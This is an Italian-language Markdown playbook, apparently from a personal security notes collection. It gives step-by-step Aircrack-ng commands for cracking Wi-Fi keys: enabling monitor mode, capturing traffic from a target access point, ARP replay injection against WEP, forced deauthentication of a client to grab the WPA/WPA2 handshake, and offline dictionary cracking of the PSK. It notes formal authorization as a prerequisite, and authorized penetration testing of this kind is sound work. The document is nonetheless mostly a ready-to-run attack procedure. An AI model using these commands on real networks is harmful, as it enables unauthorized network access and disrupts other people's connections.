---
tags: [playbook, cybersec, wireless-rf]
prerequisites: [Adattatore Wi-Fi con supporto monitor mode e packet injection, Privilegi root/sudo, Wordlist per WPA/WPA2]
date: 2026-12-13
---

# 🎯 Cracking WEP (ARP Replay) e 4-Way Handshake WPA/WPA2

## 📋 Obiettivo e Prerequisiti
- **Scopo:** Catturare IV (per WEP) o il 4-Way Handshake (per WPA/WPA2) tramite la suite Aircrack-ng e recuperare la chiave PSK in chiaro offline.
- **Prerequisiti:** Scheda wireless compatibile con packet injection; privilegi `root`/`sudo`; autorizzazione formale.

## 🔄 Flusso Operativo Passo-Passo

### Fase 1: Attivazione Monitor Mode
* **Strumento:** [[airmon-ng]]
* **Azione:**
  ```bash
  airmon-ng check kill
  airmon-ng start wlan0 11
  ```
* **Risultato atteso:** Interfaccia wireless configurata in monitor mode sul canale del target.

### Fase 2: Cattura Mirata del Traffico
* **Strumento:** [[airodump-ng]]
* **Azione:**
  ```bash
  airodump-ng -c 11 --bssid <BSSID_AP> -w capture wlan0
  ```
* **Risultato atteso:** Avvio del salvataggio pacchetti nel file `.cap`.

### Fase 3: Iniezione (ARP Replay per WEP o Deauth per WPA/WPA2)
* **Strumento:** [[aireplay-ng]]
* **Azione:**
  ```bash
  # Per WEP (ARP Request Replay):
  aireplay-ng -3 -b <BSSID_AP> -h <MAC_SORGENTE> wlan0
  # Per WPA/WPA2 (Deautenticazione client per forzare 4-Way Handshake):
  aireplay-ng -0 1 -a <BSSID_AP> -c <MAC_CLIENT> wlan0
  ```
* **Risultato atteso:** Aumento rapido degli IV (WEP) oppure cattura del `WPA handshake` in `airodump-ng`.

### Fase 4: Cracking Offline della Chiave
* **Strumento:** [[aircrack-ng]]
* **Azione:**
  ```bash
  # Per WEP:
  aircrack-ng -b <BSSID_AP> capture.cap
  # Per WPA/WPA2:
  aircrack-ng -w <wordlist> -b <BSSID_AP> capture.cap
  ```
* **Risultato atteso:** Visualizzazione della chiave PSK in chiaro (`KEY FOUND!`).

## 🔗 Riferimenti

- **Tool utilizzati:** [[airmon-ng]] · [[airodump-ng]] · [[aireplay-ng]] · [[aircrack-ng]]
- **Teoria sottostante:** [[sicurezza-wireless-wep-wpa-e-rf]]
